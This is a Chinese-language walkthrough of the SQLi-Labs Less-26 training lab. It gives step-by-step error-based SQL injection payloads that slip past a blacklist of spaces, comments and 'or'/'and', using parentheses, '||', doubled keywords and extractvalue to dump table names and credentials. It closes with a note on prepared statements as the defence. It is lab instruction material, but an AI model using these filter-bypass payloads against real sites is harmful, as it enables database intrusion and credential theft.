# SQLi-Labs Less-26 空格与注释全过滤 通关笔记

> L26 把能删的都删了：`or`、`and`、空格、`/*`、`--`、`#`、斜杠。
>
> **没有空格，`union select` 都写不成。**
>
> 这一关只能走"报错注入 + 括号代替空格"。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-26 (Trick with comments and space) |
| 地址 | `http://localhost/sqli-labs/Less-26/` |
| 参数 | GET `id` |
| 过滤 | `or`、`and`、`/*`、`--`、`#`、**所有空白**、`/`、`\` |

---

## 二、后台代码

```php
$id = preg_replace('/or/i',    "", $id);
$id = preg_replace('/and/i',   "", $id);
$id = preg_replace('/[\/\*]/', "", $id);    // /*
$id = preg_replace('/[--]/',   "", $id);    // --
$id = preg_replace('/[#]/',    "", $id);    // #
$id = preg_replace('/[\s]/',   "", $id);    // ★ 所有空白字符
$id = preg_replace('/[\/\\\\]/', "", $id);  // / 和 \

$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

### 2.1 这一关封杀了什么

| 被封杀 | 影响 |
| --- | --- |
| 空格、Tab、换行 | **`union select` 写不出来** |
| `--`、`#`、`/*` | **不能注释** |
| `or`、`and` | 只能用 `\|\|`、`&&` |

**三重封杀：没空格、没注释、没逻辑词。**

---

## 三、我的解题步骤

### 步骤 1：先用 `||` 测闭合

**没有空格也能写：**

```
?id=1'||'1'='1
```

**实测返回：**

```
Your Login name:Dumb
```

**说明 `||`（OR）没被过滤，闭合也成立。**

### 步骤 2：报错注入爆库（不用空格）

**关键技巧：用括号代替空格。**

```sql
select(database())          ← 不需要空格
concat(0x7e,database())     ← 不需要空格
extractvalue(1,concat(...)) ← 不需要空格
```

**完整 payload：**

```
?id=1'||extractvalue(1,concat(0x7e,database()))||'1'='1
```

**实测返回：**

```
XPATH syntax error: '~security'
```

### 步骤 3：爆表名（两个坑）

**坑一：`information_schema` 含 `or`，要双写 `infoorrmation_schema`。**

**坑二：`from` 和 `where` 后面要接括号，不能有空格。**

```
?id=1'||extractvalue(1,concat(0x7e,
(select(group_concat(table_name))from(infoorrmation_schema.tables)
where(table_schema=database()))))||'1'='1
```

**（实际发送时是一整行，没有换行）**

**实测：**

```
XPATH syntax error: '~emails,referers,uagents,users~'
```

### 步骤 4：爆字段

```
?id=1'||extractvalue(1,concat(0x7e,
(select(group_concat(column_name))from(infoorrmation_schema.columns)
where(table_name=0x7573657273)%26%26(table_schema=database()))))||'1'='1
```

> `%26%26` 就是 `&&`（因为在 URL 里 `&` 是参数分隔符，必须编码）
>
> `0x7573657273` 是 `'users'` 的十六进制，避免写引号

**实测：**

```
XPATH syntax error: '~id,username,password~'
```

### 步骤 5：爆数据

```
?id=1'||extractvalue(1,concat(0x7e,
(select(concat(username,0x3a,passwoorrd))from(users)where(id=1))))||'1'='1
```

> 注意 `passwoorrd`（双写），因为 `password` 含 `or`

**实测：**

```
XPATH syntax error: '~Dumb:Dumb~'
```

---

## 四、原理分析

### 4.1 没有空格，怎么分隔关键字

**三种办法：**

| 办法 | 例子 | 这关能用吗 |
| --- | --- | --- |
| 注释 `/**/` | `union/**/select` | ❌ 被删 |
| Tab / 换行 | `union%09select` | ❌ `\s` 被删 |
| **括号** | `select(...)` | ✅ **能用** |

**因为 SQL 里"函数名后直接接括号"是合法的：**

```sql
select(database())        -- 等价于 select (database())
from(users)               -- 等价于 from (users)
where(id=1)               -- 等价于 where (id=1)
```

**`from` 后面接 `(` 也能省掉空格。**

### 4.2 为什么 union 不行

**`union select` 两个词之间必须有分隔。**

**没有空格、没有注释、没有 Tab → 只能写成 `unionselect`。**

**`unionselect` 不是关键字 → 报错。**

**所以 L26 基本只能走报错注入或盲注。**

### 4.3 `&&` 为什么要写成 `%26%26`

**URL 里 `&` 是参数分隔符：**

```
?id=1'&&1=1
     └┬┘
  这里会被当成"参数结束"
```

**所以必须编码成 `%26%26`。**

### 4.4 各函数的"无空格"写法

| 正常写法 | 无空格写法 |
| --- | --- |
| `select group_concat(x) from t` | `select(group_concat(x))from(t)` |
| `where table_schema=database()` | `where(table_schema=database())` |
| `limit 0,1` | `limit(0,1)` ❌ 不行，改用 `where id=1` |
| `and x=y` | `%26%26(x=y)` |

> `limit(0,1)` 语法不合法，所以取数据时用 `where id=N` 一条条来。

---

## 五、踩坑

### 坑 1：用空格 → 被删 → 报错

**这关第一原则：不能有空格。**

### 坑 2：忘了 `infoorrmation_schema`

**会报"表不存在"。**

### 坑 3：`password` 里的 `or` 被删

**必须写 `passwoorrd`。**

### 坑 4：`&&` 写在 URL 里没编码

**`&` 会截断参数，必须 `%26%26`。**

### 坑 5：`limit(0,1)`

**不合法。用 `where(id=N)` 代替。**

### 坑 6：`extractvalue` 只显示 32 字符

**数据长就一条条取。**

---

## 六、防御

**这关最能说明：黑名单是最差的安全手段。**

```php
// 删了空格，还能用括号
// 删了注释，还能用 ||
// 删了 or，还能双写
```

**唯一正解：**

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 过滤 | 空格、注释、or/and、斜杠 |
| 对策一 | `\|\|` 代替 `or`，`%26%26` 代替 `and` |
| 对策二 | **括号代替空格** |
| 对策三 | 双写 `infoorrmation` / `passwoorrd` |
| 可行方法 | **报错注入**（union 基本写不出来） |
| 结果 | `~security`、表名、字段、`~Dumb:Dumb~` |

**一句话**：

> **删掉空格，还能用括号；删掉注释，还能用引号配平。**
>
> **黑名单永远堵不完。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MySQL: 函数调用语法](https://dev.mysql.com/doc/refman/8.0/en/function-resolution.html)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
